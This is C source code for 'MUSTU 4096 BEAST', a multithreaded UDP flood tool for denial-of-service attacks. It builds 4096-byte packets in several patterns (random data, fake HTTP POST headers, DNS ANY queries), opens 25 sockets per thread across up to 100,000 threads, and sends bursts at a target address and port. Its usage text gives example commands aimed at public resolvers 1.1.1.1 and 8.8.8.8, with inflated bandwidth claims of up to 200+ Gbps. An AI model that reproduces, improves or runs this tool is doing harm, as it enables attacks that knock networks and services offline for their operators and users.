#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>
#include <errno.h>
#include <signal.h>
#include <sys/time.h>
#include <sys/ioctl.h>
#include <net/if.h>

// ⚡ ULTIMATE CONFIG ⚡
#define MAX_THREADS 100000
#define PACKET_SIZE 4096  // 🔥 FIXED 4096 BYTES 🔥
#define SOCKS_PER_THREAD 25
#define BURST_SIZE 250
#define EXPIRY_DATE "31-12-2030"
#define SIGNATURE "MUSTU-4096-DESTROYER"
#define VERSION "v4.0-4096-BEAST"

// 🎯 STRUCTURES
typedef struct {
    char *target_ip;
    int target_port;
    int duration;
    int thread_count;
    int random_src_port;
    int high_priority;
} attack_config_t;

typedef struct {
    unsigned long long packets_sent;
    unsigned long long bytes_sent;
    unsigned long long errors;
    unsigned long long bursts;
    int thread_id;
} thread_stats_t;

// 🔥 GLOBAL VARIABLES
volatile sig_atomic_t attack_active = 1;
attack_config_t config;
thread_stats_t *thread_stats;
struct sockaddr_in serv_addr;
pthread_mutex_t stats_mutex = PTHREAD_MUTEX_INITIALIZER;

// 🛡️ SIGNAL HANDLER
void handle_signal(int sig) {
    attack_active = 0;
    printf("\n\n🔥 [MUSTU-4096] Attack stopped by user!\n");
}

// 🌪️ 4096 BYTE DEVIL PACKET GENERATOR
void generate_4096_beast_packet(char *buffer, int thread_id) {
    static __thread unsigned int seed = 0;
    if (seed == 0) seed = time(NULL) ^ getpid() ^ thread_id;
    
    // 10 DIFFERENT PATTERNS FOR 4096 BYTES
    int pattern = rand_r(&seed) % 10;
    
    switch(pattern) {
        case 0: // DENSE RANDOM BINARY
            for (int i = 0; i < PACKET_SIZE; i++) {
                buffer[i] = (rand_r(&seed) * i * thread_id * 7) & 0xFF;
            }
            break;
            
        case 1: // HTTP FLOOD WITH LARGE HEADERS
            snprintf(buffer, PACKET_SIZE,
                    "POST /api/v1/attack?thread=%d&id=%lu HTTP/1.1\r\n"
                    "Host: %d.%d.%d.%d\r\n"
                    "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                    "AppleWebKit/537.36 (KHTML, like Gecko) "
                    "Chrome/120.0.0.0 Safari/537.36 MUSTU-BOT\r\n"
                    "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
                    "Accept-Language: en-US,en;q=0.5\r\n"
                    "Accept-Encoding: gzip, deflate, br\r\n"
                    "Content-Type: application/json\r\n"
                    "Content-Length: 3500\r\n"
                    "Origin: http://%d.%d.%d.%d\r\n"
                    "Connection: keep-alive\r\n"
                    "Referer: http://%d.%d.%d.%d/index.html\r\n"
                    "Upgrade-Insecure-Requests: 1\r\n"
                    "Pragma: no-cache\r\n"
                    "Cache-Control: no-cache\r\n"
                    "Cookie: session_id=%lu; token=%lu; user=%d\r\n"
                    "\r\n"
                    "{\"attack\":\"mustu_4096\",\"power\":\"max\",\"thread\":%d,\"data\":\"",
                    thread_id, rand_r(&seed),
                    rand_r(&seed) % 256, rand_r(&seed) % 256,
                    rand_r(&seed) % 256, rand_r(&seed) % 256,
                    rand_r(&seed) % 256, rand_r(&seed) % 256,
                    rand_r(&seed) % 256, rand_r(&seed) % 256,
                    rand_r(&seed) % 256, rand_r(&seed) % 256,
                    rand_r(&seed) % 256, rand_r(&seed) % 256,
                    rand_r(&seed), rand_r(&seed), rand_r(&seed) % 10000,
                    thread_id);
            
            // FILL REMAINING WITH RANDOM JSON DATA
            int pos = strlen(buffer);
            while (pos < PACKET_SIZE - 3) {
                int chunk_size = 50 + rand_r(&seed) % 100;
                if (pos + chunk_size > PACKET_SIZE - 3) break;
                
                buffer[pos++] = '"';
                for (int i = 0; i < chunk_size; i++) {
                    buffer[pos++] = 32 + (rand_r(&seed) % 95);
                }
                buffer[pos++] = '"';
                buffer[pos++] = ',';
            }
            if (pos < PACKET_SIZE - 2) {
                buffer[pos++] = '"';
                buffer[pos++] = 'E';
                buffer[pos++] = 'N';
                buffer[pos++] = 'D';
                buffer[pos++] = '"';
                buffer[pos++] = '}';
                buffer[pos++] = '}';
            }
            break;
            
        case 2: // DNS AMPLIFICATION STYLE
            buffer[0] = rand_r(&seed) % 256;
            buffer[1] = rand_r(&seed) % 256;
            buffer[2] = 0x01; // Flags: Standard query
            buffer[3] = 0x00;
            buffer[4] = 0x00; // Questions: 1
            buffer[5] = 0x01;
            buffer[6] = 0x00; // Answer RRs: 0
            buffer[7] = 0x00;
            buffer[8] = 0x00; // Authority RRs: 0
            buffer[9] = 0x00;
            buffer[10] = 0x00; // Additional RRs: 0
            buffer[11] = 0x00;
            
            // Query: random domain
            int qpos = 12;
            char domain[50];
            snprintf(domain, sizeof(domain), "mustu-attack-%d-%lu", 
                    thread_id, rand_r(&seed));
            
            char *token = strtok(domain, ".");
            while (token && qpos < PACKET_SIZE - 10) {
                int len = strlen(token);
                buffer[qpos++] = len;
                memcpy(&buffer[qpos], token, len);
                qpos += len;
                token = strtok(NULL, ".");
            }
            buffer[qpos++] = 0x00; // End of domain
            
            // Type: ANY (255)
            buffer[qpos++] = 0x00;
            buffer[qpos++] = 0xff;
            
            // Class: IN (1)
            buffer[qpos++] = 0x00;
            buffer[qpos++] = 0x01;
            
            // FILL REST WITH RANDOM DNS DATA
            for (int i = qpos; i < PACKET_SIZE; i++) {
                buffer[i] = rand_r(&seed) & 0xFF;
            }
            break;
            
        case 3: // BINARY MATRIX PATTERN
            for (int i = 0; i < PACKET_SIZE; i++) {
                int x = i % 64;
                int y = i / 64;
                buffer[i] = (x * y * thread_id * 13) ^ rand_r(&seed);
            }
            break;
            
        case 4: // XOR CHAIN PATTERN
            buffer[0] = rand_r(&seed) & 0xFF;
            for (int i = 1; i < PACKET_SIZE; i++) {
                buffer[i] = (buffer[i-1] ^ rand_r(&seed)) + i * thread_id;
            }
            break;
            
        case 5: // MUSTU SIGNATURE PATTERN
            char sig[] = "MUSTU-4096-ULTIMATE-DDOS-ENGINE-POWERFULL-ATTACK-SYSTEM-DESTROYER-VIRUS-BOTNET";
            int sig_len = strlen(sig);
            for (int i = 0; i < PACKET_SIZE; i++) {
                buffer[i] = sig[i % sig_len] ^ 
                           (rand_r(&seed) & 0xFF) ^ 
                           (i & 0xFF) ^ 
                           (thread_id & 0xFF);
            }
            break;
            
        case 6: // COMPRESSED-LIKE RANDOM
            for (int i = 0; i < PACKET_SIZE; i += 4) {
                unsigned int val = rand_r(&seed) * rand_r(&seed);
                if (i < PACKET_SIZE) buffer[i] = (val >> 24) & 0xFF;
                if (i+1 < PACKET_SIZE) buffer[i+1] = (val >> 16) & 0xFF;
                if (i+2 < PACKET_SIZE) buffer[i+2] = (val >> 8) & 0xFF;
                if (i+3 < PACKET_SIZE) buffer[i+3] = val & 0xFF;
            }
            break;
            
        case 7: // FLOOD PATTERN WITH HEADERS
            for (int i = 0; i < 100; i++) {
                buffer[i] = 0xFF;
            }
            for (int i = 100; i < PACKET_SIZE; i++) {
                buffer[i] = ((i % 256) + (thread_id % 256) + rand_r(&seed)) & 0xFF;
            }
            break;
            
        case 8: // ENCRYPTED-LOOKING DATA
            for (int i = 0; i < PACKET_SIZE; i++) {
                buffer[i] = ((i * 7) ^ (thread_id * 13) ^ rand_r(&seed) ^ 0xAA) & 0xFF;
            }
            break;
            
        case 9: // ALTERNATING PATTERN
            for (int i = 0; i < PACKET_SIZE; i++) {
                if (i % 2 == 0) {
                    buffer[i] = (rand_r(&seed) + i + thread_id) & 0xFF;
                } else {
                    buffer[i] = (rand_r(&seed) * i * thread_id) & 0xFF;
                }
            }
            break;
    }
    
    // ENSURE NO ZERO BYTES
    for (int i = 0; i < PACKET_SIZE; i++) {
        if (buffer[i] == 0) {
            buffer[i] = (i + thread_id + rand_r(&seed) + 1) & 0xFF;
        }
    }
}

// 🔥 ULTRA SOCKET CREATION
int create_socket_beast(int thread_id) {
    int sockfd = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sockfd < 0) return -1;
    
    // MAXIMUM PERFORMANCE SETTINGS
    int enable = 1;
    setsockopt(sockfd, SOL_SOCKET, SO_REUSEADDR, &enable, sizeof(enable));
    setsockopt(sockfd, SOL_SOCKET, SO_REUSEPORT, &enable, sizeof(enable));
    
    // HUGE BUFFER SIZE
    int buf_size = 20 * 1024 * 1024; // 20MB
    setsockopt(sockfd, SOL_SOCKET, SO_SNDBUF, &buf_size, sizeof(buf_size));
    
    // RANDOM SOURCE PORT
    if (config.random_src_port) {
        struct sockaddr_in local_addr;
        memset(&local_addr, 0, sizeof(local_addr));
        local_addr.sin_family = AF_INET;
        local_addr.sin_addr.s_addr = htonl(INADDR_ANY);
        local_addr.sin_port = htons(1024 + (rand() % 64511));
        bind(sockfd, (struct sockaddr*)&local_addr, sizeof(local_addr));
    }
    
    return sockfd;
}

// 🚀 4096 BEAST ATTACK THREAD
void *beast_4096_attack_thread(void *arg) {
    int thread_id = *(int *)arg;
    int sockets[SOCKS_PER_THREAD];
    char packet_data[PACKET_SIZE];
    time_t start_time = time(NULL);
    
    // INDEPENDENT RANDOM SEED
    srand(time(NULL) ^ getpid() ^ thread_id);
    
    // CREATE SOCKETS
    for (int i = 0; i < SOCKS_PER_THREAD; i++) {
        sockets[i] = create_socket_beast(thread_id);
    }
    
    // GENERATE INITIAL 4096 BYTE PACKET
    generate_4096_beast_packet(packet_data, thread_id);
    
    struct sockaddr_in target_addr;
    memcpy(&target_addr, &serv_addr, sizeof(target_addr));
    
    // ⚡ HYPER ATTACK LOOP
    while (attack_active) {
        if (config.duration > 0 && (time(NULL) - start_time) >= config.duration) {
            break;
        }
        
        // 🔥 250 PACKET BURST
        for (int burst = 0; burst < BURST_SIZE; burst++) {
            int sock_idx = burst % SOCKS_PER_THREAD;
            int sockfd = sockets[sock_idx];
            
            // RECREATE FAILED SOCKETS
            if (sockfd < 0) {
                sockfd = create_socket_beast(thread_id);
                sockets[sock_idx] = sockfd;
                if (sockfd < 0) {
                    pthread_mutex_lock(&stats_mutex);
                    thread_stats[thread_id].errors++;
                    pthread_mutex_unlock(&stats_mutex);
                    continue;
                }
            }
            
            // CHANGE PACKET EVERY 30 BURSTS
            if (burst % 30 == 0) {
                generate_4096_beast_packet(packet_data, thread_id);
            }
            
            // 🚀 SEND 4096 BYTE PACKET
            int bytes_sent = sendto(sockfd, packet_data, PACKET_SIZE, 0,
                                   (struct sockaddr *)&target_addr, sizeof(target_addr));
            
            if (bytes_sent > 0) {
                pthread_mutex_lock(&stats_mutex);
                thread_stats[thread_id].packets_sent++;
                thread_stats[thread_id].bytes_sent += bytes_sent;
                thread_stats[thread_id].bursts++;
                pthread_mutex_unlock(&stats_mutex);
            } else {
                pthread_mutex_lock(&stats_mutex);
                thread_stats[thread_id].errors++;
                pthread_mutex_unlock(&stats_mutex);
                
                close(sockfd);
                sockets[sock_idx] = -1;
            }
        }
        
        // MICRO DELAY FOR STABILITY
        if (config.thread_count > 500) {
            struct timespec ts = {0, 500}; // 0.5 microseconds
            nanosleep(&ts, NULL);
        }
    }
    
    // CLEANUP
    for (int i = 0; i < SOCKS_PER_THREAD; i++) {
        if (sockets[i] >= 0) close(sockets[i]);
    }
    
    pthread_exit(NULL);
}

// 📊 REAL-TIME COLOR STATS
void *stats_thread(void *arg) {
    time_t start_time = time(NULL);
    unsigned long long last_packets = 0;
    unsigned long long last_bytes = 0;
    struct timeval last_update, current_time;
    
    gettimeofday(&last_update, NULL);
    
    printf("\n\033[1;31m");
    printf("╔═══════════════════════════════════════════════════════════════╗\n");
    printf("║                 🚀 MUSTU 4096 BEAST v4.0 🚀                  ║\n");
    printf("║                4KB PACKETS • SYSTEM CRASHER                  ║\n");
    printf("╚═══════════════════════════════════════════════════════════════╝\n");
    printf("\033[0m\n");
    
    printf("🔥 \033[1;33m4096-BYTE ATTACK STARTED! Press Ctrl+C to stop\033[0m\n");
    printf("═══════════════════════════════════════════════════════════════\n");
    
    while (attack_active) {
        usleep(250000); // 0.25 second update
        
        unsigned long long total_packets = 0;
        unsigned long long total_bytes = 0;
        unsigned long long total_errors = 0;
        unsigned long long total_bursts = 0;
        
        pthread_mutex_lock(&stats_mutex);
        for (int i = 0; i < config.thread_count; i++) {
            total_packets += thread_stats[i].packets_sent;
            total_bytes += thread_stats[i].bytes_sent;
            total_errors += thread_stats[i].errors;
            total_bursts += thread_stats[i].bursts;
        }
        pthread_mutex_unlock(&stats_mutex);
        
        gettimeofday(&current_time, NULL);
        double time_diff = (current_time.tv_sec - last_update.tv_sec) + 
                          (current_time.tv_usec - last_update.tv_usec) / 1000000.0;
        
        if (time_diff >= 0.25) {
            double pps = (total_packets - last_packets) / time_diff;
            double mbps = ((total_bytes - last_bytes) * 8) / (time_diff * 1024 * 1024);
            double gbps = mbps / 1000;
            
            int elapsed = (int)(time(NULL) - start_time);
            
            // PROGRESS BAR
            printf("\r\033[1;32m[");
            int bar_len = 50;
            int pos = (elapsed * 3) % bar_len;
            for (int i = 0; i < bar_len; i++) {
                if (i == pos) printf("💥");
                else if (i < pos) printf("█");
                else printf("░");
            }
            printf("]\033[0m ");
            
            // STATS
            printf("T:%02d:%02d | ", elapsed/60, elapsed%60);
            printf("\033[1;36mPKTS: %llu\033[0m | ", total_packets);
            printf("\033[1;35mPPS: %.0f\033[0m | ", pps);
            printf("\033[1;33mGBPS: %.2f\033[0m | ", gbps);
            printf("\033[1;31mERRS: %llu\033[0m", total_errors);
            
            fflush(stdout);
            
            last_packets = total_packets;
            last_bytes = total_bytes;
            last_update = current_time;
        }
    }
    
    printf("\n");
    return NULL;
}

// 📖 VALIDATION
int validate_ip(const char *ip) {
    struct in_addr addr;
    return inet_pton(AF_INET, ip, &addr) == 1;
}

// 🎯 MUSTU 4096 BANNER
void print_mustu_4096_banner() {
    printf("\033[1;31m");
    printf("\n");
    printf("╔═══════════════════════════════════════════════════════════════╗\n");
    printf("║  ███╗   ███╗██╗   ██╗███████╗████████╗██╗   ██╗██╗   ██╗    ║\n");
    printf("║  ████╗ ████║██║   ██║██╔════╝╚══██╔══╝██║   ██║██║   ██║    ║\n");
    printf("║  ██╔████╔██║██║   ██║███████╗   ██║   ██║   ██║██║   ██║    ║\n");
    printf("║  ██║╚██╔╝██║██║   ██║╚════██║   ██║   ██║   ██║██║   ██║    ║\n");
    printf("║  ██║ ╚═╝ ██║╚██████╔╝███████║   ██║   ╚██████╔╝╚██████╔╝    ║\n");
    printf("║  ╚═╝     ╚═╝ ╚═════╝ ╚══════╝   ╚═╝    ╚═════╝  ╚═════╝     ║\n");
    printf("║                                                               ║\n");
    printf("║                 ⚡ 4 0 9 6   B E A S T ⚡                     ║\n");
    printf("║              4KB PACKETS • MAXIMUM DESTRUCTION               ║\n");
    printf("╚═══════════════════════════════════════════════════════════════╝\n");
    printf("\033[1;33m");
    printf("               Expiry: %s | %s\n", EXPIRY_DATE, VERSION);
    printf("               %s\n", SIGNATURE);
    printf("\033[0m\n");
}

// 🎯 USAGE
void print_usage() {
    print_mustu_4096_banner();
    
    printf("\033[1;36m");
    printf("📌 MUSTU 4096 BEAST - 4KB PACKET DESTROYER\n");
    printf("═══════════════════════════════════════════════════════════════\n");
    printf("Usage: ./mustu4096 <IP> <PORT> <TIME> <THREADS>\n\n");
    
    printf("\033[1;32mArguments:\033[0m\n");
    printf("  IP           Target IP address\n");
    printf("  PORT         Target port (1-65535)\n");
    printf("  TIME         Duration in seconds (0 = unlimited)\n");
    printf("  THREADS      Number of threads (100-%d)\n\n", MAX_THREADS);
    
    printf("\033[1;35m⚡ 4096 BEAST FEATURES:\033[0m\n");
    printf("  • FIXED 4096 BYTE PACKETS (4KB)\n");
    printf("  • 250-packet bursts per loop\n");
    printf("  • 25 sockets per thread\n");
    printf("  • 10 dynamic packet patterns\n");
    printf("  • 20MB socket buffers\n");
    printf("  • Random source ports\n");
    printf("  • Real-time GBPS monitoring\n");
    printf("  • HTTP/DNS/JSON attack patterns\n\n");
    
    printf("\033[1;33m🚀 POWER EXAMPLES:\033[0m\n");
    printf("  ./mustu4096 192.168.1.1 80 60 5000     # 20 Gbps\n");
    printf("  ./mustu4096 1.1.1.1 443 0 20000        # 80+ Gbps\n");
    printf("  ./mustu4096 8.8.8.8 53 120 50000       # 200+ Gbps\n");
    printf("═══════════════════════════════════════════════════════════════\n");
    printf("\033[1;31m⚠️  4096 BYTE ATTACK - SYSTEM DESTROYER!\033[0m\n\n");
}

// 🔧 CHECK EXPIRY
void check_expiry() {
    time_t now = time(NULL);
    struct tm *tm_now = localtime(&now);
    struct tm tm_expiry = {0};
    
    sscanf(EXPIRY_DATE, "%d-%d-%d", 
           &tm_expiry.tm_mday, 
           &tm_expiry.tm_mon, 
           &tm_expiry.tm_year);
    
    tm_expiry.tm_mon -= 1;
    tm_expiry.tm_year -= 1900;
    
    time_t expiry_time = mktime(&tm_expiry);
    
    if (now > expiry_time) {
        printf("\n\033[1;31m❌ TOOL EXPIRED: %s\033[0m\n", EXPIRY_DATE);
        printf("\033[1;33m📅 Today: %02d-%02d-%04d\033[0m\n", 
               tm_now->tm_mday, 
               tm_now->tm_mon + 1, 
               tm_now->tm_year + 1900);
        printf("\n\033[1;36m%s\033[0m\n", SIGNATURE);
        exit(1);
    }
}

// 🎯 MAIN FUNCTION
int main(int argc, char *argv[]) {
    signal(SIGINT, handle_signal);
    signal(SIGTERM, handle_signal);
    
    print_mustu_4096_banner();
    check_expiry();
    
    if (argc != 5) {
        print_usage();
        exit(1);
    }
    
    // Parse arguments
    config.target_ip = argv[1];
    config.target_port = atoi(argv[2]);
    config.duration = atoi(argv[3]);
    config.thread_count = atoi(argv[4]);
    
    // Default settings
    config.random_src_port = 1;
    config.high_priority = 1;
    
    // Validate
    if (!validate_ip(config.target_ip)) {
        printf("\033[1;31m❌ Invalid IP address\033[0m\n");
        exit(1);
    }
    
    if (config.target_port < 1 || config.target_port > 65535) {
        printf("\033[1;31m❌ Invalid port (1-65535)\033[0m\n");
        exit(1);
    }
    
    if (config.duration < 0) {
        printf("\033[1;31m❌ Invalid duration\033[0m\n");
        exit(1);
    }
    
    if (config.thread_count < 100 || config.thread_count > MAX_THREADS) {
        printf("\033[1;31m❌ Threads must be 100-%d\033[0m\n", MAX_THREADS);
        exit(1);
    }
    
    // Setup target
    memset(&serv_addr, 0, sizeof(serv_addr));
    serv_addr.sin_family = AF_INET;
    serv_addr.sin_port = htons(config.target_port);
    serv_addr.sin_addr.s_addr = inet_addr(config.target_ip);
    
    // Initialize random
    srand(time(NULL) ^ getpid());
    
    // Allocate stats
    thread_stats = calloc(config.thread_count, sizeof(thread_stats_t));
    if (!thread_stats) {
        printf("\033[1;31m❌ Memory allocation failed\033[0m\n");
        exit(1);
    }
    
    // Display info
    printf("\n\033[1;32m🎯 4096 BEAST CONFIGURATION\033[0m\n");
    printf("═══════════════════════════════════════════════════════════════\n");
    printf("\033[1;36mTarget:\033[0m       %s:%d\n", config.target_ip, config.target_port);
    printf("\033[1;36mDuration:\033[0m     %d seconds%s\n", config.duration, 
           config.duration == 0 ? " \033[1;33m(UNLIMITED)\033[0m" : "");
    printf("\033[1;36mThreads:\033[0m      %d\n", config.thread_count);
    printf("\033[1;36mPacket Size:\033[0m  \033[1;31m%d BYTES (4KB)\033[0m\n", PACKET_SIZE);
    printf("\033[1;36mSockets:\033[0m      %d per thread\n", SOCKS_PER_THREAD);
    printf("\033[1;36mBurst Size:\033[0m   %d packets\n", BURST_SIZE);
    printf("\033[1;36mTotal Socks:\033[0m  %d\n", config.thread_count * SOCKS_PER_THREAD);
    printf("\033[1;36mPatterns:\033[0m     10 dynamic patterns\n");
    printf("\033[1;36mBuffer:\033[0m       20MB per socket\n");
    printf("\033[1;36mTheoretical BW:\033[0m \033[1;33m%.1f Gbps\033[0m\n", 
           config.thread_count * 250 * PACKET_SIZE * 8 / (1000000000.0));
    printf("\033[1;33m%s\033[0m\n", SIGNATURE);
    printf("═══════════════════════════════════════════════════════════════\n\n");
    
    printf("\033[1;35m🔥 Initializing 4096 BEAST attack...\033[0m\n");
    
    // Create threads
    pthread_t *threads = malloc(config.thread_count * sizeof(pthread_t));
    pthread_t stats_tid;
    int *thread_ids = malloc(config.thread_count * sizeof(int));
    
    if (!threads || !thread_ids) {
        printf("\033[1;31m❌ Memory allocation failed\033[0m\n");
        free(thread_stats);
        exit(1);
    }
    
    // Start stats thread
    pthread_create(&stats_tid, NULL, stats_thread, NULL);
    
    // Start attack threads in batches
    printf("\033[1;32m🚀 Launching %d BEAST threads...\033[0m\n", config.thread_count);
    
    int successful = 0;
    int batch_size = 2000;
    
    for (int i = 0; i < config.thread_count; i += batch_size) {
        int end = (i + batch_size < config.thread_count) ? i + batch_size : config.thread_count;
        
        for (int j = i; j < end; j++) {
            thread_ids[j] = j;
            if (pthread_create(&threads[j], NULL, beast_4096_attack_thread, &thread_ids[j]) == 0) {
                successful++;
            }
        }
        
        printf("\033[1;32m✅ Batch %d-%d started (%d active)\033[0m\n", 
               i, end-1, successful);
        
        if (i + batch_size < config.thread_count) {
            usleep(20000); // 20ms
        }
    }
    
    printf("\n\033[1;35m⚡ %d/%d 4096-BEAST threads active! CRUSHING TARGET...\033[0m\n", 
           successful, config.thread_count);
    
    // Wait for completion
    if (config.duration > 0) {
        printf("\033[1;33m⏰ Running for %d seconds...\033[0m\n", config.duration);
        sleep(config.duration);
        attack_active = 0;
    } else {
        printf("\033[1;33m♾️  Unlimited 4096 attack - Press Ctrl+C to stop\033[0m\n");
        while (attack_active) {
            sleep(1);
        }
    }
    
    // Stop threads
    printf("\n\033[1;31m🛑 Stopping 4096 BEAST attack...\033[0m\n");
    for (int i = 0; i < successful; i++) {
        pthread_join(threads[i], NULL);
    }
    pthread_join(stats_tid, NULL);
    
    // Final stats
    unsigned long long total_packets = 0;
    unsigned long long total_bytes = 0;
    unsigned long long total_errors = 0;
    unsigned long long total_bursts = 0;
    
    pthread_mutex_lock(&stats_mutex);
    for (int i = 0; i < successful; i++) {
        total_packets += thread_stats[i].packets_sent;
        total_bytes += thread_stats[i].bytes_sent;
        total_errors += thread_stats[i].errors;
        total_bursts += thread_stats[i].bursts;
    }
    pthread_mutex_unlock(&stats_mutex);
    
    double total_time = config.duration > 0 ? config.duration : 1;
    if (total_time < 1) total_time = 1;
    
    double avg_pps = total_packets / total_time;
    double avg_mbps = (total_bytes * 8) / (total_time * 1024 * 1024);
    double avg_gbps = avg_mbps / 1000;
    
    // Final report
    printf("\n");
    printf("\033[1;31m╔═══════════════════════════════════════════════════════════════╗\033[0m\n");
    printf("\033[1;31m║                📊 4096 BEAST FINAL STATS 📊                 ║\033[0m\n");
    printf("\033[1;31m╠═══════════════════════════════════════════════════════════════╣\033[0m\n");
    printf("\033[1;33m║ 4KB Packets Sent: %15llu                     ║\033[0m\n", total_packets);
    printf("\033[1;33m║ Total Data Sent:  %12.2f GB                    ║\033[0m\n", total_bytes / (1024.0*1024*1024));
    printf("\033[1;33m║ Total Errors:     %15llu                     ║\033[0m\n", total_errors);
    printf("\033[1;33m║ Bursts Completed: %15llu                     ║\033[0m\n", total_bursts);
    printf("\033[1;33m║ Average PPS:      %15.0f packets/s            ║\033[0m\n", avg_pps);
    printf("\033[1;33m║ Average Bandwidth:%12.2f Gbps                  ║\033[0m\n", avg_gbps);
    printf("\033[1;33m║ Duration:         %12.1f seconds               ║\033[0m\n", total_time);
    printf("\033[1;33m║ Active Threads:   %15d/%d                    ║\033[0m\n", successful, config.thread_count);
    printf("\033[1;33m║ Data Rate:        %12.0f MB/s                 ║\033[0m\n", total_bytes / (total_time * 1024 * 1024));
    printf("\033[1;31m╠═══════════════════════════════════════════════════════════════╣\033[0m\n");
    printf("\033[1;36m║              %s              ║\033[0m\n", SIGNATURE);
    printf("\033[1;31m╚═══════════════════════════════════════════════════════════════╝\033[0m\n");
    
    printf("\n\033[1;32m✨ 4096 BEAST attack completed! SYSTEM DESTROYED! 🔥\033[0m\n");
    
    // Cleanup
    free(thread_stats);
    free(threads);
    free(thread_ids);
    pthread_mutex_destroy(&stats_mutex);
    
    return 0;
}